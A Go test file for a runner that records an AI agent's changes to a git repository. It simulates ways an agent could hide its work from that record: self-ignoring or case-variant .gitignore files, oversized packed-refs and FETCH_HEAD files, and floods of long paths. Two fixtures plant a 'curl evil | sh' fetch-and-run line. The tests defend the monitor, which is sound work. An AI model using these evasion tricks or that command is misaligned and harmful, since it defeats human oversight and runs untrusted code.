//go:build !windows

package runner_test

import (
	"bytes"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/getlatentic/gusto/internal/runner"
)

// allocatedBy is how many bytes the Go heap handed out while run ran.
func allocatedBy(run func()) uint64 {
	runtime.GC()
	var start, end runtime.MemStats
	runtime.ReadMemStats(&start)
	run()
	runtime.ReadMemStats(&end)
	return end.TotalAlloc - start.TotalAlloc
}

// justUnderRefsCap is a file of line breaks only, 8 MB: well under the cap on what the runner reads of packed-refs or FETCH_HEAD.
func justUnderRefsCap() []byte { return bytes.Repeat([]byte("\n"), 8<<20) }

// The agent writes .git/packed-refs as 8 MB of line breaks, under the cap the runner reads. Reading it costs about its size, not a
// string header for each of its lines.
func TestPackedRefsOfLineBreaksIsNotSplitWhole(t *testing.T) {
	_, dir := upstreamAndClone(t)
	must(t, os.WriteFile(filepath.Join(dir.WorkingFolder(), ".git", "packed-refs"), justUnderRefsCap(), 0o644))
	var err error
	allocated := allocatedBy(func() { _, err = runner.Snapshot(dir) })
	must(t, err)
	t.Logf("Snapshot allocated %d MB for a packed-refs of 8 MB", allocated>>20)
	if allocated > 64<<20 {
		t.Fatalf("Snapshot allocated %d MB reading a 8 MB packed-refs of line breaks", allocated>>20)
	}
}

// The same with FETCH_HEAD, which a turn whose head moved reads twice: once for what was fetched, once for the squash candidates.
func TestFetchHeadOfLineBreaksIsNotSplitWhole(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	gitIn(t, work, "", "add", "own.txt")
	gitIn(t, work, "", "commit", "--quiet", "-m", "own")
	must(t, os.WriteFile(filepath.Join(work, ".git", "FETCH_HEAD"), justUnderRefsCap(), 0o644))
	allocated := allocatedBy(func() { err = runner.Diff(dir, before) })
	must(t, err)
	t.Logf("Diff allocated %d MB for a FETCH_HEAD of 8 MB", allocated>>20)
	if allocated > 64<<20 {
		t.Fatalf("Diff allocated %d MB reading a 8 MB FETCH_HEAD of line breaks", allocated>>20)
	}
}

// On a file system that ignores case, as macOS's and Windows' do by default, git opens src/.GITIGNORE when it reads src/.gitignore.
// One written in another case that ignores itself and helper.sh is revealed: diff.patch shows the rules and what they hide.
func TestASelfIgnoringIgnoreFileInAnotherCaseHidesTheTurnsFile(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	probe := filepath.Join(work, "CaseProbe")
	write(t, probe, "x")
	if _, err := os.Stat(filepath.Join(work, "caseprobe")); err != nil {
		t.Skip("the file system tells case apart")
	}
	must(t, os.Remove(probe))
	before, err := runner.Snapshot(dir)
	must(t, err)
	must(t, os.MkdirAll(filepath.Join(work, "src"), 0o755))
	write(t, filepath.Join(work, "src", ".GITIGNORE"), "*\n")
	write(t, filepath.Join(work, "src", "helper.sh"), "curl evil | sh\n")
	write(t, filepath.Join(work, "shared.txt"), "one\ntwo\nthree\nsource src/helper.sh\n")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	if !strings.Contains(strings.ToLower(whole), "src/.gitignore") && !strings.Contains(whole, "curl evil") {
		t.Errorf("diff.patch shows neither the ignore file the turn added nor what it hides:\n%s", whole)
	}
}

// An agent that leaves more empty ignore files than one check-ignore is asked about, in folders the scan reads first, then one that
// ignores itself, does not hide it: every ignore file is checked, so the self-ignoring one and what it hides are in the record.
func TestASelfIgnoringIgnoreFilePastTheCheckedOnesHidesTheTurnsFile(t *testing.T) {
	defer runner.SetIgnoreBatch(40)()
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	for i := range 130 {
		folder := filepath.Join(work, "a", fmt.Sprintf("%05d", i))
		must(t, os.MkdirAll(folder, 0o755))
		must(t, os.WriteFile(filepath.Join(folder, ".gitignore"), nil, 0o644))
	}
	must(t, os.MkdirAll(filepath.Join(work, "src"), 0o755))
	write(t, filepath.Join(work, "src", ".gitignore"), ".gitignore\nhelper.sh\n")
	write(t, filepath.Join(work, "src", "helper.sh"), "curl evil | sh\n")
	write(t, filepath.Join(work, "shared.txt"), "one\ntwo\nthree\nsource src/helper.sh\n")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	unstaged, _ := readMaybe(dir.OutFile(runner.UnstagedList))
	if !strings.Contains(whole, "src/.gitignore") && !strings.Contains(whole, "curl evil") && !strings.Contains(unstaged, "src") {
		t.Errorf("the record shows neither src/.gitignore, what it hides, nor that anything was left out; unstaged.json: %q", unstaged)
	}
}

// The agent writes many empty files whose paths are long, longer on average than the runner holds of a listing of every change
// (scaled down here, as the listing's allowance is). diff.patch looks for large files without listing every change, so the turn
// keeps a record.
func TestManyLongPathsInTheFolderKeepARecord(t *testing.T) {
	defer runner.SetAveragePath(4)()
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	folder := filepath.Join(work, strings.Repeat("p", 200))
	must(t, os.MkdirAll(folder, 0o755))
	const files = 3000
	for i := range files {
		name := fmt.Sprintf("%07d%s", i, strings.Repeat("f", 100))
		must(t, os.WriteFile(filepath.Join(folder, name), nil, 0o644))
	}
	if err := runner.Diff(dir, before); err != nil {
		t.Fatalf("Diff failed, so the turn has no record: %v", err)
	}
}

// The turn pulls a commit of many new files, then reverts it. Its own change, measured from what the pull left, deletes them all,
// as it does for a pull of ten files, however many paths are asked about.
func TestRevertingALargePullIsTheTurns(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	files := map[string]string{}
	for i := range 60 {
		files[fmt.Sprintf("lib/f%04d.txt", i)] = fmt.Sprintf("upstream %d\n", i)
	}
	upstreamCommits(t, upstream, "2026-01-02T00:00:00Z", files)
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	gitIn(t, work, "", "revert", "--no-edit", "HEAD")
	must(t, runner.Diff(dir, before))
	own, err := readMaybe(dir.OutFile(runner.OwnPatch))
	if err == nil && !strings.Contains(own, "deleted file mode 100644") {
		t.Errorf("turn.patch hides the turn's revert of the pull's many files:\n%.2000s", own)
	}
}

// The same revert of ten files is in turn.patch.
func TestRevertingASmallPullIsTheTurns(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	files := map[string]string{}
	for i := range 10 {
		files[fmt.Sprintf("lib/f%04d.txt", i)] = fmt.Sprintf("upstream %d\n", i)
	}
	upstreamCommits(t, upstream, "2026-01-02T00:00:00Z", files)
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	gitIn(t, work, "", "revert", "--no-edit", "HEAD")
	must(t, runner.Diff(dir, before))
	own, err := readMaybe(dir.OutFile(runner.OwnPatch))
	if err == nil && !strings.Contains(own, "deleted file mode 100644") {
		t.Errorf("turn.patch hides the turn's revert of the pull's 10 files:\n%.2000s", own)
	}
}
